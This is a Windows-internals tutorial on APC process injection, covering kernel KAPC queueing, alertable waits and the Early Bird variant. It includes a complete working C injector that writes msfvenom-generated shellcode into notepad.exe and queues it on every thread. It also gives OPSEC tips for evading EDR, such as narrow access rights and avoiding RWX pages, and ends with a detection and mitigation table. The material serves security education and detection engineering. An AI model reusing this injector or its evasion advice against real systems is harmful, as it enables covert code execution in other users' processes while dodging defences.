---
title: "APC Injection: Alertable Threads, KAPC Internals & QueueUserAPC"
description: "First-principles breakdown of Windows Asynchronous Procedure Calls (APCs), kernel-mode KAPC queueing, alertable wait states, classic vs Early Bird injection, a working C implementation, and EDR detection telemetry."
pubDate: 2026-08-29
category: "Windows Internals"
difficulty: "intermediate"
featured: true
order: 8
tags: ["windows-internals", "apc-injection", "malware-development", "edr-evasion"]
series: "Windows Internals"
part: 1
---

Asynchronous Procedure Calls (APCs) are a core Windows execution mechanism designed so threads can run queued callbacks asynchronously in their own context—most commonly to complete asynchronous I/O operations. Offensive tooling abuses this same mechanism to schedule shellcode on an existing thread inside another process instead of creating a brand-new thread with `CreateRemoteThread`.

Understanding APC injection requires looking beyond the `QueueUserAPC` Win32 API and tracing how the Windows kernel stores, queues, and delivers APC objects across the user/kernel boundary.

---

## Why Attackers Prefer APC Injection Over `CreateRemoteThread`

Classic remote thread injection allocates executable memory in a target process and calls `CreateRemoteThread` pointing at the payload. From a telemetry perspective, that leaves an obvious cross-process thread-creation event:

```text
CreateRemoteThread:
  [Injector] --CreateRemoteThread--> [Target Process]
    ├─ Allocates RWX/RX memory in target
    ├─ Spawns a BRAND NEW thread (Sysmon Event ID 8)
    ├─ Thread Win32StartAddress points to unbacked memory
    └─ Kernel callback PsSetCreateThreadNotifyRoutine fires

Classic APC Injection:
  [Injector] --QueueUserAPC--------> [Existing Thread in Target]
    ├─ Allocates memory in target (still observable)
    ├─ Reuses an EXISTING thread (no new thread created)
    ├─ Thread start address remains legitimate (e.g., ntdll!RtlUserThreadStart)
    └─ Executes only when the thread enters an alertable wait state
```

Reusing an existing thread does not make injection invisible—it shifts *which* detection invariants break. Modern EDRs still monitor cross-process memory allocation, memory protection changes, `QueueUserAPC`/`NtQueueApcThread` calls via ETW Threat Intelligence, and abnormal call stacks pointing into unbacked `MEM_PRIVATE` pages.

---

## Kernel Internals: How Windows Queues and Delivers APCs

Every Windows thread is represented in kernel mode by an `ETHREAD` structure, whose embedded `KTHREAD` contains a `KAPC_STATE` structure (`ApcState`). Inside `KAPC_STATE`, Windows maintains two doubly linked lists:

- **`ApcListHead[KernelMode]`** — kernel-mode APCs (special and normal), executed at `APC_LEVEL` or `PASSIVE_LEVEL` before returning control to user mode.
- **`ApcListHead[UserMode]`** — user-mode APCs queued via `QueueUserAPC`, `NtQueueApcThread`, or asynchronous I/O completion.

```text
KTHREAD
  └─ KAPC_STATE (ApcState)
       ├─ ApcListHead[KernelMode] ──> [KAPC] ──> [KAPC]
       ├─ ApcListHead[UserMode]   ──> [KAPC] ──> [KAPC]
       ├─ Process                 (owning KPROCESS)
       ├─ KernelApcInProgress
       ├─ KernelApcPending
       └─ UserApcPending
```

When user-mode code calls `QueueUserAPC`, the execution path crosses into the kernel:

1. `kernelbase!QueueUserAPC` validates arguments and invokes `ntdll!NtQueueApcThread`.
2. `ntdll!NtQueueApcThread` transitions via `syscall` into `ntoskrnl!NtQueueApcThread`.
3. The kernel allocates a `KAPC` object with `ExAllocatePool2`, initializes it with `KeInitializeApc` (setting the target `KTHREAD`, `UserMode` processor mode, and the caller's routine pointer), and inserts it into the target thread's `ApcListHead[UserMode]` via `KeInsertQueueApc`.
4. Nothing executes yet. The kernel only marks `UserApcPending` when the target thread is actually in an **alertable wait state** (or when a special user-mode APC is explicitly requested).
5. When the thread resumes from the wait and transitions back from kernel mode to user mode, `ntoskrnl!KiDeliverApc` pops the `KAPC`, transfers execution to `ntdll!KiUserApcDispatcher` in user mode, and invokes the queued callback.

### Alertable Wait States

Standard user-mode APCs **only** execute when the target thread explicitly enters an alertable wait by passing `TRUE` (`bAlertable`) to an extended wait API:

```c
SleepEx(milliseconds, TRUE);                                  // TRUE = alertable
WaitForSingleObjectEx(handle, time, TRUE);                    // TRUE = alertable
WaitForMultipleObjectsEx(count, handles, wait, time, TRUE);
MsgWaitForMultipleObjectsEx(count, handles, time, mask, MWMO_ALERTABLE);
SignalObjectAndWait(handleToSignal, handleToWaitOn, time, TRUE);
```

> **Note:** Calling `Sleep(1000)` is **not** alertable (`bAlertable = FALSE`). Any standard user-mode APC queued to that thread stays pending in `ApcListHead[UserMode]` until the thread either calls an alertable wait or exits.

### Two Important Variants Beyond Classic APC

1. **Early Bird APC Injection:** Spawns a legitimate process (e.g., `svchost.exe` or `notepad.exe`) in a `CREATE_SUSPENDED` state, writes shellcode into it, calls `QueueUserAPC` on the primary thread *before* its first user-mode instruction executes, and calls `ResumeThread`. Because `ntdll!LdrInitializeThunk` calls `NtTestAlert` during process initialization, the queued APC fires reliably without waiting for application behavior.
2. **Special User-Mode APCs (`NtQueueApcThreadEx` / `QueueUserAPC2`):** Introduced in Windows 10 RS5+ (and exposed via `QueueUserAPC2` in newer Windows SDKs with `QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC`), these bypass the alertable wait requirement by interrupting the thread on its next transition out of kernel mode.

---

## Step-by-Step Classic APC Injection Workflow

```text
Step 1: Enumerate target process & threads
        Open process handle (PROCESS_VM_OPERATION | PROCESS_VM_WRITE)
        Snapshot threads and open handles (THREAD_SET_CONTEXT)

Step 2: Allocate & write payload
        VirtualAllocEx() -> reserve & commit payload region
        WriteProcessMemory() -> copy position-independent shellcode

Step 3: Queue APC on candidate threads
        QueueUserAPC((PAPCFUNC)remoteBuffer, hThread, 0)
        Kernel inserts KAPC into each thread's ApcListHead[UserMode]

Step 4: Wait for alertable execution
        When any targeted thread enters an alertable wait,
        KiDeliverApc -> ntdll!KiUserApcDispatcher runs the payload
```

### Step 1 — Opening the Process and Enumerating Threads

In production tooling, request only the minimal access rights required rather than `PROCESS_ALL_ACCESS` and `THREAD_ALL_ACCESS`, because broad access masks are strong behavioral indicators in Sysmon Event ID 10 and kernel handle-audit callbacks (`ObRegisterCallbacks`):

- Process rights: `PROCESS_VM_OPERATION | PROCESS_VM_WRITE`
- Thread rights: `THREAD_SET_CONTEXT`

```c
// Open the target process (lab example uses PROCESS_ALL_ACCESS for brevity)
HANDLE hProcess = OpenProcess(
    PROCESS_ALL_ACCESS,
    FALSE,
    targetPID
);

// Snapshot all threads on the system (0 = all processes)
HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);

THREADENTRY32 te = { sizeof(te) };
if (Thread32First(hSnapshot, &te)) {
    do {
        if (te.th32OwnerProcessID == targetPID) {
            HANDLE hThread = OpenThread(THREAD_SET_CONTEXT, FALSE, te.th32ThreadID);
            // Save or queue APC on hThread
        }
    } while (Thread32Next(hSnapshot, &te));
}
CloseHandle(hSnapshot);
```

### Step 2 — Allocating and Writing Shellcode

`VirtualAllocEx` reserves and commits virtual memory inside the target process's address space, and `WriteProcessMemory` copies the payload bytes into that buffer.

> **OPSEC:** Allocating `PAGE_EXECUTE_READWRITE` (`RWX`) immediately creates a high-confidence anomaly for memory scanners (such as Moneta or Hunt-Sleeping-Beacons). A cleaner sequence allocates `PAGE_READWRITE`, writes the payload, and flips permissions to `PAGE_EXECUTE_READ` with `VirtualProtectEx` before queueing the APC.

### Step 3 — Queueing the APC

```c
QueueUserAPC(
    (PAPCFUNC)remoteBuffer,  // Cast payload address to APC callback pointer
    hThread,                 // Handle with THREAD_SET_CONTEXT
    0                        // Optional ULONG_PTR parameter passed to callback
);
```

In classic injection against a running GUI process, operators queue the APC across multiple threads because user mode cannot directly guarantee which thread will enter an alertable wait first. This carries a stability risk: if *more than one* thread enters an alertable wait, the payload may execute multiple times unless guarded by synchronization or run via Early Bird against a single suspended thread.

---

## Complete Working Lab Code (x64 C)

The following complete lab implementation targets a running `notepad.exe` process inside an isolated Windows VM using a standard `calc.exe` demonstration payload generated with:

```bash
msfvenom -p windows/x64/exec CMD=calc.exe -f c
```

```c
#include <Windows.h>
#include <TlHelp32.h>
#include <stdio.h>

// Demo payload: spawns calc.exe
// Generated with: msfvenom -p windows/x64/exec CMD=calc.exe -f c
unsigned char shellcode[] = {
    0xfc, 0x48, 0x83, 0xe4, 0xf0, 0xe8, 0xc0, 0x00,
    0x00, 0x00, 0x41, 0x51, 0x41, 0x50, 0x52, 0x51,
    0x56, 0x48, 0x31, 0xd2, 0x65, 0x48, 0x8b, 0x52,
    0x60, 0x48, 0x8b, 0x52, 0x18, 0x48, 0x8b, 0x52,
    0x20, 0x48, 0x8b, 0x72, 0x50, 0x48, 0x0f, 0xb7,
    0x4a, 0x4a, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0,
    0xac, 0x3c, 0x61, 0x7c, 0x02, 0x2c, 0x20, 0x41,
    0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0xe2, 0xed,
    0x52, 0x41, 0x51, 0x48, 0x8b, 0x52, 0x20, 0x8b,
    0x42, 0x3c, 0x48, 0x01, 0xd0, 0x8b, 0x80, 0x88,
    0x00, 0x00, 0x00, 0x48, 0x85, 0xc0, 0x74, 0x67,
    0x48, 0x01, 0xd0, 0x50, 0x8b, 0x48, 0x18, 0x44,
    0x8b, 0x40, 0x20, 0x49, 0x01, 0xd0, 0xe3, 0x56,
    0x48, 0xff, 0xc9, 0x41, 0x8b, 0x34, 0x88, 0x48,
    0x01, 0xd6, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0,
    0xac, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1,
    0x38, 0xe0, 0x75, 0xf1, 0x4c, 0x03, 0x4c, 0x24,
    0x08, 0x45, 0x39, 0xd1, 0x75, 0xd8, 0x58, 0x44,
    0x8b, 0x40, 0x24, 0x49, 0x01, 0xd0, 0x66, 0x41,
    0x8b, 0x0c, 0x48, 0x44, 0x8b, 0x40, 0x1c, 0x49,
    0x01, 0xd0, 0x41, 0x8b, 0x04, 0x88, 0x48, 0x01,
    0xd0, 0x41, 0x58, 0x41, 0x58, 0x5e, 0x59, 0x5a,
    0x41, 0x58, 0x41, 0x59, 0x41, 0x5a, 0x48, 0x83,
    0xec, 0x20, 0x41, 0x52, 0xff, 0xe0, 0x58, 0x41,
    0x59, 0x5a, 0x48, 0x8b, 0x12, 0xe9, 0x57, 0xff,
    0xff, 0xff, 0x5d, 0x48, 0xba, 0x01, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8d, 0x8d,
    0x01, 0x01, 0x00, 0x00, 0x41, 0xba, 0x31, 0x8b,
    0x6f, 0x87, 0xff, 0xd5, 0xbb, 0xe0, 0x1d, 0x2a,
    0x0a, 0x41, 0xba, 0xa6, 0x95, 0xbd, 0x9d, 0xff,
    0xd5, 0x48, 0x83, 0xc4, 0x28, 0x3c, 0x06, 0x7c,
    0x0a, 0x80, 0xfb, 0xe0, 0x75, 0x05, 0xbb, 0x47,
    0x13, 0x72, 0x6f, 0x6a, 0x00, 0x59, 0x41, 0x89,
    0xda, 0xff, 0xd5, 0x63, 0x61, 0x6c, 0x63, 0x2e,
    0x65, 0x78, 0x65, 0x00
};

DWORD FindProcessId(const char* processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };

    if (Process32First(hSnapshot, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, processName) == 0) {
                CloseHandle(hSnapshot);
                return pe.th32ProcessID;
            }
        } while (Process32Next(hSnapshot, &pe));
    }

    CloseHandle(hSnapshot);
    return 0;
}

int main(void) {
    const char* targetName = "notepad.exe";
    DWORD targetPID = FindProcessId(targetName);

    if (targetPID == 0) {
        printf("[-] Could not find %s — open it first!\n", targetName);
        return 1;
    }

    printf("[+] Found %s — PID: %lu\n", targetName, targetPID);

    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    PVOID remoteBuffer = VirtualAllocEx(
        hProcess,
        NULL,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!remoteBuffer) {
        printf("[-] VirtualAllocEx failed: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }

    printf("[+] Allocated memory at: 0x%p\n", remoteBuffer);

    if (!WriteProcessMemory(hProcess, remoteBuffer, shellcode, sizeof(shellcode), NULL)) {
        printf("[-] WriteProcessMemory failed: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = { sizeof(te) };
    int apcCount = 0;

    if (Thread32First(hSnapshot, &te)) {
        do {
            if (te.th32OwnerProcessID == targetPID) {
                HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);
                if (hThread) {
                    if (QueueUserAPC((PAPCFUNC)remoteBuffer, hThread, 0)) {
                        printf("[+] APC queued to TID: %lu\n", te.th32ThreadID);
                        apcCount++;
                    }
                    CloseHandle(hThread);
                }
            }
        } while (Thread32Next(hSnapshot, &te));
    }

    CloseHandle(hSnapshot);
    printf("[+] Total APCs queued: %d\n", apcCount);
    printf("[+] Interact with Notepad to trigger an alertable wait state.\n");

    Sleep(10000);
    CloseHandle(hProcess);
    return 0;
}
```

> **Note:** On modern Windows 11, `notepad.exe` is a packaged store app with multiple helper threads and may spawn tabs in child processes. If classic APC queueing does not trigger immediately, interact with File → Open or test against a simple custom target loop calling `SleepEx(1000, TRUE)` in the lab.

---

## Building and Observing in a Lab VM

```text
1. Visual Studio 2022 -> New Project -> Console App (C++) -> APCInjection
2. Paste the code above and set Platform = x64
3. Build -> Build Solution

Before running:
  - Launch notepad.exe (target)
  - Launch Process Explorer / Process Hacker 2 (inspect memory & threads)
  - Launch Process Monitor (filter: Process Name is notepad.exe)

4. Run APCInjection.exe inside the isolated Windows VM
5. Interact with Notepad to trigger an alertable wait and observe calc.exe
```

### What to Observe in Process Explorer

```text
During APC Injection:
  1. notepad.exe -> Memory tab
     Look for a private RWX region (MEM_PRIVATE) with no backing module name.
  2. notepad.exe -> Handles tab
     No new file handles on disk for the payload itself.
  3. Process tree after execution
     calc.exe spawns as a child process of notepad.exe because Notepad's
     own thread executed the queued APC callback.

Comparison with Process Hollowing:
  1. Process Hollowing creates notepad.exe SUSPENDED (1 thread, Suspended state).
  2. After resume, the process image region is replaced/unbacked at ImageBase.
  3. Memory strings reflect the injected PE instead of Notepad.
```

---

## Detection, Telemetry & Mitigations

Even though APC injection avoids `Sysmon Event ID 8` (`CreateRemoteThread`), defenders have multiple reliable detection layers:

| Telemetry Source | Signal / Artifact | Caveat |
|---|---|---|
| **ETW (`Microsoft-Windows-Threat-Intelligence`)** | `KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE` captures remote `NtQueueApcThread` calls directly from the kernel | Requires PPL-protected consumer (EDR/Defender) |
| **Sysmon Event ID 10** | Cross-process `OpenProcess` with `PROCESS_VM_OPERATION \| PROCESS_VM_WRITE` | High volume unless filtered by target & access mask |
| **Memory Scanning** | Executable `MEM_PRIVATE` region without a backing file on disk | Must distinguish JIT runtimes (browsers, .NET) |
| **Call Stack Analysis** | Return address in `KiUserApcDispatcher` transferring into unbacked memory | Strong low-FP signal when combined with ETW |
| **Child Process Anomalies** | Unexpected child processes (e.g., `notepad.exe -> cmd.exe / calc.exe`) | Detects post-execution fallout rather than injection itself |

**Defensive hardening:**
- Enable **Control Flow Guard (CFG)** and **Arbitrary Code Guard (ACG)** where supported to block dynamic creation/execution of unsigned private code pages.
- Use **Attack Surface Reduction (ASR)** rules and modern EDR sensors subscribed to `Microsoft-Windows-Threat-Intelligence`.
- Alert on cross-process `THREAD_SET_CONTEXT` handle requests targeting LOLBins or system services.

---

## References

- Microsoft Learn — [`QueueUserAPC` function (`processthreadsapi.h`)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc)
- Microsoft Learn — [Asynchronous Procedure Calls (Win32 documentation)](https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls)
- Microsoft Learn — [`NtQueueApcThread` / `QueueUserAPC2` (`processthreadsapi.h`)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc2)
- MITRE ATT&CK — [T1055.004: Process Injection — Asynchronous Procedure Call](https://attack.mitre.org/techniques/T1055/004/)
- Pavel Yosifovich, Alex Ionescu, Mark Russinovich, David Solomon — *Windows Internals, Part 1* (7th Edition), Chapter 4 (Threads & APCs)
